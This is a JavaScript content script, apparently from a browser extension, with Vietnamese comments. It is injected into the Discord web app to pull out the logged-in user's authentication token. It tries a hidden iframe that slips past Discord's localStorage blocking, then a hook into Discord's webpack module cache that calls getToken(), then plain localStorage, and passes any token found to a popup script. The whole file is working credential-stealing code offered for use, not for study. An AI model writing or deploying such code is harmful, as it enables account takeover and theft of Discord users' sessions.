// inject.js
// Script này sẽ được nhúng thẳng vào trang web Discord để chạy trong môi trường của nó.
// Discord lưu trữ Token trong LocalStorage (ẩn) hoặc memory, hoặc trong IndexedDB, 
// nhưng cách dễ nhất là lợi dụng hàm webpackChunkdiscord_app có sẵn trên window object
// hoặc lấy qua mảng localStorage bị giấu.

function extractDiscordToken() {
    try {
        // Cách 1: Đọc localStorage gián tiếp qua iFrame. Discord chặn localStorage ở trang chính,
        // nhưng có thể tạo iFrame trống để vòng qua sandbox đọc localStorage của origin.
        const iframe = document.createElement('iframe');
        iframe.style.display = 'none';
        document.body.appendChild(iframe);

        let token = iframe.contentWindow.localStorage.token;
        document.body.removeChild(iframe);

        if (token) {
            // Token thường bọc trong dấu ngoặc kép '"mã_token"'
            token = token.replace(/"/g, '');
            if (token.length > 30) {
                return token;
            }
        }
    } catch (e) {
        console.warn("Cách lấy token qua iframe thất bại:", e);
    }

    try {
        // Cách 2: Intercept webpack (Phức tạp hơn nhưng phổ biến)
        // Hook vào mảng chunk webpack của discord để lấy module chứa token
        let token = null;
        window.webpackChunkdiscord_app.push([
            [Math.random()],
            {},
            (req) => {
                // Lọc tất cả các modules
                for (const m of Object.keys(req.c).map((x) => req.c[x].exports).filter((x) => x)) {
                    if (m.default && m.default.getToken !== undefined) {
                        token = m.default.getToken();
                        break;
                    }
                    if (m.getToken !== undefined) {
                        token = m.getToken();
                        break;
                    }
                }
            }
        ]);
        if (token && token.length > 30) {
            return token;
        }
    } catch (e) {
        console.warn("Cách lấy token qua webpack thất bại:", e);
    }

    // Nếu token vẫn rỗng, fallback về localstorage bình thường (hên xui)
    try {
        let t = window.localStorage.getItem('token');
        if (t) {
            t = t.replace(/"/g, '');
            if (t.length > 30) return t;
        }
    } catch (e) { }

    return null; // Không lấy được thì fail
}

// Gọi hàm và trả kết quả về cho popup.js
extractDiscordToken();
